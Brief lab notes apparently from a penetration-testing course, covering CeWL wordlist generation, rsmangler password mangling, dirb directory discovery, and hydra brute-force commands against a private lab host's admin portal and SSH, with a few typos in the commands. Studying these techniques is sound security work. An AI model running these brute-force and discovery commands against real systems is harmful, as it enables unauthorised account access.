# CEWL Notes 
* Cewl is a custome wordlest generator included in Kali it crawls websites and creates a custom wordlist. 
   * `cewl http://10.0.5.21/bios/samwise > samwise.txt`
# rsmangler 
* rsmanger is a tool that takes wordlists and "mangles" them by adding letters,numbers,years,mix case, special character and various other flags. 
   * `rsmangler -file your_file_name.txt --output output_file.txt -min 9 -max 12`
   * The -min flag just means that it will use a minimum of 9 characters and -max is maximum 12 characters

# Finding hidden directories 
* Dirb command can find hidden directories 

   * `dirb http://10.0.5.21 /usr/share/wordlists/dirb/common.txt -r`
# hydra 

* Targeting portal login 
   * `sudo hydra -l frodo -P frodo_mangled.txt http-post://10.0.5.21/admin -t 4`
* Targeting ssh 
   * 'sudo hyrdra -l frodo.baggins -P frodo_mangled.txt 10.0.5.21 -t 8 ssh
